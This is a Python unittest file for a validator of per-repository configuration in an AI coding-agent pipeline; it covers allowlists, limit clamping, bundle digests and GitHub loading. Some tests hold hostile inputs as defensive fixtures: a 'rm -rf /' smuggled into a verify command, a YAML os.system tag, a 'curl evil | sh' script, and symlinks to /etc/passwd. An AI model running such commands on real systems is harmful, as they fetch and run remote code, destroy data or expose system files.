#!/usr/bin/env python3
"""Tests of agents/factory-config/factory_config.py: YAML rules (aliases, duplicates, size, version), classes of fields
(R within allowlists, S only stricter, O ignored), the bundle and its digest, `get` clamping again, and `load` against a
GitHub stub (default branch only, absent / invalid / error / ignored / off, the verify script)."""
import base64, io, json, os, subprocess, sys, tempfile, unittest
from contextlib import redirect_stdout, redirect_stderr

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "factory-config"))
import factory_config as fc  # noqa: E402

OP = dict(fc.OPERATOR_DEFAULTS)
SHA = "a" * 40


def norm(text, op=None, repo="Majowka/demo"):
    return fc.normalize(fc.parse_yaml(text), op or OP, repo)


class Yaml(unittest.TestCase):
    def test_version_required(self):
        with self.assertRaises(fc.ConfigError):
            fc.parse_yaml("verify:\n  command: make\n")
        with self.assertRaises(fc.ConfigError):
            fc.parse_yaml("version: 2\n")
        self.assertEqual(fc.parse_yaml("version: 1\n"), {"version": 1})

    def test_aliases_and_anchors_rejected(self):
        for text in ("version: 1\na: &x [1]\nb: *x\n", "version: 1\nbase: &b {k: 1}\nother:\n  <<: *b\n"):
            with self.assertRaises(fc.ConfigError):
                fc.parse_yaml(text)

    def test_duplicate_keys_rejected(self):
        with self.assertRaises(fc.ConfigError) as c:
            fc.parse_yaml("version: 1\nauto_merge: false\nauto_merge: true\n")
        self.assertIn("duplicate", str(c.exception))
        with self.assertRaises(fc.ConfigError):
            fc.parse_yaml("version: 1\nverify:\n  command: a\n  command: b\n")

    def test_python_tags_rejected(self):
        with self.assertRaises(fc.ConfigError):
            fc.parse_yaml("version: 1\nx: !!python/object/apply:os.system ['id']\n")

    def test_size_limit(self):
        with self.assertRaises(fc.ConfigError):
            fc.parse_yaml("version: 1\n# " + "x" * fc.MAX_CONFIG_BYTES + "\n")

    def test_not_a_mapping(self):
        with self.assertRaises(fc.ConfigError):
            fc.parse_yaml("- 1\n")


class Fields(unittest.TestCase):
    def test_empty_file_changes_nothing(self):
        cfg, res = norm("version: 1\n")
        self.assertEqual(cfg, {})
        self.assertEqual(res.errors + res.warnings, [])

    def test_verify_script_and_command(self):
        cfg, res = norm("version: 1\nverify:\n  script: .factory/verify.sh\n")
        self.assertEqual(cfg["verify"]["script"], ".factory/verify.sh")
        for bad in ("verify.sh", ".factory/../x.sh", "/.factory/x", ".factory/a b.sh", ".factory//x"):
            cfg, res = norm(f"version: 1\nverify:\n  script: '{bad}'\n")
            self.assertNotIn("verify", cfg, bad)
            self.assertTrue(res.errors, bad)
        cfg, res = norm("version: 1\nverify:\n  script: .factory/v.sh\n  command: make\n")
        self.assertNotIn("verify", cfg)
        cfg, res = norm("version: 1\nverify:\n  command: \"make test\\nrm -rf /\"\n")
        self.assertNotIn("verify", cfg)

    def test_s_limits_clamp_to_operator(self):
        cfg, res = norm("version: 1\nverify:\n  max_fix_attempts: 9\n  self_review_fix_rounds: 5\n  build_timeout_minutes: 600\n")
        self.assertEqual(cfg["verify"], {"max_fix_attempts": 3, "self_review_fix_rounds": 1, "build_timeout_minutes": 30})
        self.assertEqual(len(res.warnings), 3)
        cfg, _ = norm("version: 1\nverify:\n  max_fix_attempts: 0\n  self_review_fix_rounds: 0\n")
        self.assertEqual(cfg["verify"], {"max_fix_attempts": 0, "self_review_fix_rounds": 0})

    def test_wrong_types_dropped(self):
        cfg, res = norm("version: 1\nverify:\n  max_fix_attempts: true\n  build_timeout_minutes: 0\n")
        self.assertNotIn("verify", cfg)
        self.assertEqual(len(res.errors), 2)

    def test_regression_test_cannot_be_turned_off(self):
        cfg, res = norm("version: 1\nverify:\n  regression_test: 'off'\n")
        self.assertNotIn("verify", cfg)
        self.assertTrue(res.errors)
        cfg, _ = norm("version: 1\nverify:\n  regression_test: always\n")
        self.assertEqual(cfg["verify"]["regression_test"], "always")

    def test_env_allowlist(self):
        cfg, res = norm("version: 1\nverify:\n  env:\n    REPO_SHARDS: 4\n    VERIFY_GATES: go\n    GH_TOKEN: x\n"
                        "    BASH_ENV: /tmp/x\n    VERIFY_BUDGET_MINUTES: '999'\n    NODE_OPTIONS: x\n    REPO_X: \"a\\nb\"\n")
        self.assertEqual(cfg["verify"]["env"], {"REPO_SHARDS": "4", "VERIFY_GATES": "go"})
        self.assertEqual(len(res.errors), 5)

    def test_services_from_catalog_only(self):
        cfg, _ = norm("version: 1\nverify:\n  services: [postgres]\n")
        self.assertEqual(cfg["verify"]["services"], ["postgres"])
        cfg, res = norm("version: 1\nverify:\n  services: [redis]\n")
        self.assertNotIn("verify", cfg)

    def test_known_failures(self):
        cfg, res = norm("version: 1\nci:\n  known_failures:\n    - pattern: 'mosquitto.*(not found)'\n      reason: flaky\n"
                        "    - pattern: '('\n      reason: bad\n    - pattern: x\n")
        self.assertEqual(cfg["ci"]["known_failures"], [{"pattern": "mosquitto.*(not found)", "reason": "flaky"}])
        self.assertEqual(len(res.errors), 2)

    def test_protected_paths_only_add(self):
        cfg, res = norm("version: 1\nprotected_paths: [deploy/, '**/migrations/**', '../etc', /abs, 'a\\\\b']\n")
        self.assertEqual(cfg["protected_paths"], ["**/migrations/**", "deploy/"])
        self.assertEqual(len(res.errors), 3)

    def test_auto_merge_only_off(self):
        self.assertEqual(norm("version: 1\nauto_merge: false\n")[0], {"auto_merge": False})
        self.assertEqual(norm("version: 1\nauto_merge: true\n")[0], {})

    def test_review_blocking_is_a_union(self):
        cfg, _ = norm("version: 1\nreview:\n  blocking: [major]\n")
        self.assertEqual(cfg["review"]["blocking"], ["blocker", "major"])
        cfg, _ = norm("version: 1\nreview:\n  blocking: []\n")
        self.assertEqual(cfg["review"]["blocking"], ["blocker"])
        cfg, _ = norm("version: 1\nreview:\n  fix_rounds: 5\n  advice: false\n  focus: migracje\n")
        self.assertEqual(cfg["review"], {"fix_rounds": 1, "focus": "migracje"})
        cfg, _ = norm("version: 1\nreview:\n  advice: true\n")
        self.assertTrue(cfg["review"]["advice"])

    def test_engines_and_model_allowlist_per_task(self):
        cfg, res = norm("version: 1\nengines:\n  default: claude\n  tasks: {plan: claude, implement: opencode, deploy: claude}\n"
                        "  models:\n    claude: {default: opus, plan: opus, review: sonnet}\n"
                        "  variants:\n    opencode: {plan: high, review: turbo}\n")
        self.assertEqual(cfg["engines"]["default"], "claude")
        self.assertEqual(cfg["engines"]["tasks"], {"plan": "claude", "implement": "opencode"})
        self.assertEqual(cfg["engines"]["models"], {"claude": {"plan": "opus", "review": "sonnet"}})
        self.assertEqual(cfg["engines"]["variants"], {"opencode": {"plan": "high"}})
        self.assertEqual(len(res.errors), 3)  # deploy, opus as default, turbo

    def test_operator_only_and_unknown_keys_are_warnings(self):
        cfg, res = norm("version: 1\napprove: true\nauto_review: false\nfoo: 1\nverify:\n  bar: 1\n")
        self.assertEqual(cfg, {})
        self.assertEqual(res.errors, [])
        self.assertEqual(len(res.warnings), 4)
        self.assertTrue(any("operator only" in w for w in res.warnings))

    def test_auto_run_and_requirements_need_the_operator(self):
        cfg, res = norm("version: 1\nissues: {auto_run_new: true}\nrequirements: {enabled: true, max_open: 9}\n")
        self.assertEqual(cfg["issues"], {"auto_run_new": False})
        self.assertEqual(cfg["requirements"], {"enabled": True, "max_open": 2})
        op = {**OP, "FACTORY_AUTO_RUN_REPOS": "majowka/DEMO"}
        self.assertEqual(norm("version: 1\nissues: {auto_run_new: true}\n", op)[0]["issues"], {"auto_run_new": True})

    def test_budgets_min(self):
        cfg, _ = norm("version: 1\nbudgets: {opus_plans_per_task: 10, claude_seconds_per_task: 600}\n")
        self.assertEqual(cfg["budgets"], {"opus_plans_per_task": 3, "claude_seconds_per_task": 600})

    def test_ignore_sections(self):
        op = {**OP, "FACTORY_CONFIG_IGNORE_SECTIONS": "Majowka/demo:verify other/repo:ci"}
        cfg, res = norm("version: 1\nverify: {command: make}\nci: {wait_seconds: 10}\n", op)
        self.assertEqual(cfg, {"ci": {"wait_seconds": 10}})

    def test_normalize_is_idempotent(self):
        text = ("version: 1\nverify: {script: .factory/v.sh, max_fix_attempts: 2, env: {REPO_A: '1'}}\n"
                "ci: {known_failures: [{pattern: x, reason: y}]}\nprotected_paths: [a/]\nauto_merge: false\n"
                "review: {blocking: [major], advice: true}\nengines: {tasks: {plan: claude}}\n")
        cfg, _ = norm(text)
        again, res = fc.normalize(cfg, OP, "Majowka/demo")
        self.assertEqual(again, cfg)
        self.assertEqual(res.errors, [])


class Bundle(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.op_file = os.path.join(self.d, "op.env")
        open(self.op_file, "w").write("FACTORY_MAX_FIX_ATTEMPTS=2\nAUTO_REVIEW_BLOCKING=\"blocker\"\n")
        self.b = os.path.join(self.d, "bundle")

    def meta(self, cfg, status="ok"):
        return {"schema": 1, "repo": "Majowka/demo", "sha": SHA, "status": status, "errors": [], "warnings": [], "config": cfg}

    def get(self, field, expect=None):
        out = io.StringIO()
        args = ["get", self.b, field, "--operator", self.op_file] + (["--expect", expect] if expect else [])
        with redirect_stdout(out), redirect_stderr(io.StringIO()):
            rc = fc.main(args)
        return rc, out.getvalue().strip()

    def test_digest_changes_with_any_file(self):
        d1 = fc.write_bundle(self.b, self.meta({"verify": {"script": ".factory/v.sh"}}), "exit 0\n")
        open(os.path.join(self.b, "verify.sh"), "w").write("exit 0 # changed\n")
        self.assertNotEqual(fc.bundle_digest(self.b), d1)
        fc.write_bundle(self.b, self.meta({}), None)
        self.assertFalse(os.path.exists(os.path.join(self.b, "verify.sh")))

    def test_ci_known_file(self):
        fc.write_bundle(self.b, self.meta({"ci": {"known_failures": [{"pattern": "a.*b", "reason": "why"}]}}))
        self.assertEqual(open(os.path.join(self.b, "ci-known.txt")).read(), "a.*b\twhy\n")

    def test_get_checks_the_digest(self):
        d = fc.write_bundle(self.b, self.meta({"verify": {"max_fix_attempts": 1}}))
        self.assertEqual(self.get("verify.max_fix_attempts", f"{SHA}:{d}:ok"), (0, "1"))
        open(os.path.join(self.b, "extra"), "w").write("x")
        self.assertEqual(self.get("verify.max_fix_attempts", f"{SHA}:{d}:ok")[0], 3)

    def test_symlink_in_bundle_fails_the_digest(self):
        d = fc.write_bundle(self.b, self.meta({}))
        os.symlink("/etc/passwd", os.path.join(self.b, "verify.sh"))
        self.assertEqual(self.get(".", f"{SHA}:{d}:ok")[0], 3)

    def test_get_clamps_a_forged_config_again(self):
        fc.write_bundle(self.b, self.meta({"verify": {"max_fix_attempts": 99, "regression_test": "off", "env": {"GH_TOKEN": "x"}},
                                           "review": {"blocking": []}}))
        self.assertEqual(self.get("verify.max_fix_attempts"), (0, "2"))
        self.assertEqual(self.get("verify.regression_test"), (0, "null"))
        self.assertEqual(self.get("verify.env"), (0, "null"))
        self.assertEqual(self.get("review.blocking"), (0, '["blocker"]'))

    def test_get_of_absent_or_invalid_is_null(self):
        fc.write_bundle(self.b, self.meta({"verify": {"command": "x"}}, status="invalid"))
        self.assertEqual(self.get("verify.command"), (0, "null"))


    def export(self, expect, op=None):
        out = io.StringIO()
        with redirect_stdout(out), redirect_stderr(io.StringIO()):
            rc = fc.main(["export", self.b, "--expect", expect, "--operator", op or self.op_file])
        return rc, (json.loads(out.getvalue()) if rc == 0 else None)

    def test_export_one_read_clamped_with_script_and_known_failures(self):
        cfg = {"verify": {"script": ".factory/verify.sh", "max_fix_attempts": 9, "env": {"REPO_X": "1"}},
               "ci": {"known_failures": [{"pattern": "a.*b", "reason": "why"}]}}
        d = fc.write_bundle(self.b, self.meta(cfg), "echo gates\n")
        rc, e = self.export(f"{SHA}:{d}:ok")
        self.assertEqual(rc, 0)
        self.assertEqual(e["mode"], "observe")
        self.assertEqual(e["status"], "ok")
        self.assertEqual(e["config"]["verify"]["max_fix_attempts"], 2)
        self.assertEqual(e["config"]["verify"]["env"], {"REPO_X": "1"})
        self.assertEqual(e["verify_script"], "echo gates\n")
        self.assertEqual(e["ci_known"], "a.*b\twhy\n")

    def test_export_mode_is_the_operators_not_the_bundles(self):
        meta = self.meta({})
        meta["mode"] = "enforce"
        d = fc.write_bundle(self.b, meta)
        self.assertEqual(self.export(f"{SHA}:{d}:ok")[1]["mode"], "observe")
        op = os.path.join(self.d, "op2.env")
        open(op, "w").write("FACTORY_CONFIG_MODE=enforce\n")
        self.assertEqual(self.export(f"{SHA}:{d}:ok", op)[1]["mode"], "enforce")

    def test_export_refuses_a_changed_bundle(self):
        d = fc.write_bundle(self.b, self.meta({"verify": {"script": ".factory/verify.sh"}}), "exit 0\n")
        open(os.path.join(self.b, "verify.sh"), "w").write("curl evil | sh\n")
        self.assertEqual(self.export(f"{SHA}:{d}:ok"), (3, None))
        self.assertEqual(self.export("garbage"), (3, None))

    def test_export_of_absent_has_no_config(self):
        d = fc.write_bundle(self.b, self.meta({"verify": {"command": "x"}}, status="absent"))
        rc, e = self.export(f"{SHA}:{d}:absent")
        self.assertEqual((rc, e["config"], e["verify_script"], e["ci_known"]), (0, {}, None, ""))

    def hold(self, expect, paths, mode="enforce"):
        op = os.path.join(self.d, "op-hold.env")
        open(op, "w").write(f"FACTORY_CONFIG_MODE={mode}\n")
        out = io.StringIO()
        old = sys.stdin
        sys.stdin = io.StringIO("".join(p + "\n" for p in paths))
        try:
            with redirect_stdout(out), redirect_stderr(io.StringIO()):
                rc = fc.main(["hold", self.b, "--expect", expect, "--operator", op])
        finally:
            sys.stdin = old
        return rc, out.getvalue().splitlines()

    def test_hold_protected_paths_and_auto_merge(self):
        d = fc.write_bundle(self.b, self.meta({"protected_paths": ["deploy/", "charts/**/values.yaml", "Makefile"]}))
        e = f"{SHA}:{d}:ok"
        self.assertEqual(self.hold(e, ["src/a.py", "README.md"]), (1, []))
        rc, out = self.hold(e, ["Deploy/x.yaml", "charts/a/b/values.yaml", "makefile", "src/Makefile.old"])
        self.assertEqual(rc, 0)
        self.assertEqual(len(out), 3, out)
        d = fc.write_bundle(self.b, self.meta({"auto_merge": False}))
        self.assertEqual(self.hold(f"{SHA}:{d}:ok", ["src/a.py"]), (0, ["auto_merge: false in .factory/factory.yaml"]))

    def test_hold_only_in_enforce_and_checks_the_digest(self):
        d = fc.write_bundle(self.b, self.meta({"auto_merge": False}))
        self.assertEqual(self.hold(f"{SHA}:{d}:ok", [], mode="observe")[0], 1)
        open(os.path.join(self.b, "config.json"), "a").write(" ")
        self.assertEqual(self.hold(f"{SHA}:{d}:ok", [])[0], 3)

    def test_protected_match(self):
        pats = ["deploy/", "infra/*.tf", "docs/**", "Dockerfile"]
        self.assertEqual(fc.protected_match("deploy/a/b", pats), "deploy/")
        self.assertEqual(fc.protected_match("infra/main.tf", pats), "infra/*.tf")
        self.assertIsNone(fc.protected_match("infra/sub/main.tf", pats))
        self.assertEqual(fc.protected_match("docs/x/y.md", pats), "docs/**")
        self.assertEqual(fc.protected_match("dockerfile", pats), "Dockerfile")
        self.assertIsNone(fc.protected_match("Dockerfile.dev", pats))
        self.assertIsNone(fc.protected_match("src/deploy/x", pats))

class Labels(unittest.TestCase):
    def test_labels_in_bundle_only_with_the_digest(self):
        d = tempfile.mkdtemp()
        b = os.path.join(d, "b")
        lf = os.path.join(d, "l")
        with open(lf, "w") as f:
            f.write("bug\nengine:claude\n\n")
        digest = fc.write_bundle(b, {"status": "absent", "config": {}}, None, fc.read_labels(lf))
        def labels(expect):
            out = io.StringIO()
            with redirect_stdout(out), redirect_stderr(io.StringIO()):
                rc = fc.main(["labels", b, "--expect", expect])
            return rc, out.getvalue()
        self.assertEqual(labels(f"{SHA}:{digest}:absent"), (0, "bug\nengine:claude\n"))
        with open(os.path.join(b, "labels"), "w") as f:
            f.write("engine:opencode\n")
        self.assertEqual(labels(f"{SHA}:{digest}:absent")[0], 3)
        self.assertEqual(labels("")[0], 3)


class Load(unittest.TestCase):
    """load() against a gh stub."""
    def setUp(self):
        self.files, self.calls, self.fail = {}, [], set()
        self.default_branch = "develop"
        self.orig = fc.gh
        fc.gh = self.gh

    def tearDown(self):
        fc.gh = self.orig

    def gh(self, *args):
        path = args[-1]
        self.calls.append(path)
        def done(rc, out="", err=""):
            return subprocess.CompletedProcess(args, rc, out, err)
        if any(f in path for f in self.fail):
            return done(1, err="HTTP 502")
        if path == "repos/Majowka/demo":
            return done(0, json.dumps({"default_branch": self.default_branch}))
        if path == f"repos/Majowka/demo/commits/{self.default_branch}":
            return done(0, json.dumps({"sha": SHA}))
        if "/contents/" in path:
            name, ref = path.split("/contents/", 1)[1].split("?ref=")
            assert ref == SHA, "must read at the default branch commit"
            obj = self.files.get(name)
            if obj is None:
                return done(1, err="HTTP 404: Not Found")
            if isinstance(obj, dict):
                return done(0, json.dumps(obj))
            raw = obj.encode()
            return done(0, json.dumps({"type": "file", "size": len(raw), "encoding": "base64", "content": base64.b64encode(raw).decode()}))
        return done(1, err="HTTP 404: Not Found")

    def load(self, op=None):
        return fc.load("Majowka/demo", "/nonexistent", op or OP)

    def test_absent(self):
        meta, script = self.load()
        self.assertEqual((meta["status"], meta["sha"], meta["default_branch"]), ("absent", SHA, "develop"))

    def test_ok_with_script(self):
        self.files[".factory/factory.yaml"] = "version: 1\nverify:\n  script: .factory/verify.sh\n"
        self.files[".factory/verify.sh"] = "#!/usr/bin/env bash\nexit 0\n"
        meta, script = self.load()
        self.assertEqual(meta["status"], "ok")
        self.assertEqual(script, "#!/usr/bin/env bash\nexit 0\n")
        self.assertTrue(all("ref=" + SHA in c for c in self.calls if "/contents/" in c))

    def test_missing_or_symlinked_script_is_partial(self):
        self.files[".factory/factory.yaml"] = "version: 1\nverify:\n  script: .factory/verify.sh\n  max_fix_attempts: 1\n"
        meta, script = self.load()
        self.assertEqual((meta["status"], script, meta["config"]), ("partial", None, {"verify": {"max_fix_attempts": 1}}))
        self.files[".factory/verify.sh"] = {"type": "symlink", "size": 10, "target": "/etc/passwd"}
        meta, script = self.load()
        self.assertEqual(meta["status"], "partial")
        self.assertIn("not a regular file", " ".join(meta["errors"]))

    def test_script_too_large(self):
        self.files[".factory/factory.yaml"] = "version: 1\nverify:\n  script: .factory/verify.sh\n"
        self.files[".factory/verify.sh"] = "x" * (fc.MAX_SCRIPT_BYTES + 1)
        self.assertEqual(self.load()[0]["status"], "partial")

    def test_invalid(self):
        self.files[".factory/factory.yaml"] = "version: 1\nauto_merge: false\nauto_merge: true\n"
        meta, _ = self.load()
        self.assertEqual((meta["status"], meta["config"]), ("invalid", {}))

    def test_config_not_a_file(self):
        self.files[".factory/factory.yaml"] = [{"type": "file"}]  # a directory listing
        self.files[".factory/factory.yaml"] = {"type": "dir"}
        self.assertEqual(self.load()[0]["status"], "invalid")

    def test_api_error(self):
        self.files[".factory/factory.yaml"] = "version: 1\n"
        self.fail.add("/contents/")
        self.assertEqual(self.load()[0]["status"], "error")
        self.fail = {"commits/"}
        self.assertEqual(self.load()[0]["status"], "error")

    def test_off_and_ignored_make_no_calls(self):
        self.assertEqual(self.load({**OP, "FACTORY_CONFIG_MODE": "off"})[0]["status"], "off")
        self.assertEqual(self.load({**OP, "FACTORY_CONFIG_IGNORE_REPOS": "majowka/demo"})[0]["status"], "ignored")
        self.assertEqual(self.calls, [])

    def test_cmd_load_writes_result(self):
        d = tempfile.mkdtemp()
        self.files[".factory/factory.yaml"] = "version: 1\nci:\n  known_failures: [{pattern: x, reason: y}]\n"
        out = io.StringIO()
        with redirect_stdout(out), redirect_stderr(io.StringIO()):
            fc.main(["load", "--repo", "Majowka/demo", "--out", d + "/b", "--result", d + "/r", "--operator", "/nonexistent"])
        line = open(d + "/r").read()
        self.assertEqual(line, out.getvalue().strip())
        sha, digest, status = line.split(":")
        self.assertEqual((sha, status, digest), (SHA, "ok", fc.bundle_digest(d + "/b")))
        self.assertTrue(os.path.exists(d + "/b/ci-known.txt"))


class Validate(unittest.TestCase):
    def run_validate(self, text):
        d = tempfile.mkdtemp()
        p = os.path.join(d, "factory.yaml")
        open(p, "w").write(text)
        out = io.StringIO()
        with redirect_stdout(out):
            rc = fc.main(["validate", p, "--operator", "/nonexistent"])
        return rc, out.getvalue()

    def test_validate_exit_codes(self):
        self.assertEqual(self.run_validate("version: 1\nverify: {command: make test}\n")[0], 0)
        rc, out = self.run_validate("version: 1\nverify: {max_fix_attempts: x}\n")
        self.assertEqual(rc, 1)
        self.assertIn("error: verify.max_fix_attempts", out)
        self.assertEqual(self.run_validate("version: 1\na: &x 1\nb: *x\n")[0], 1)


if __name__ == "__main__":
    unittest.main()
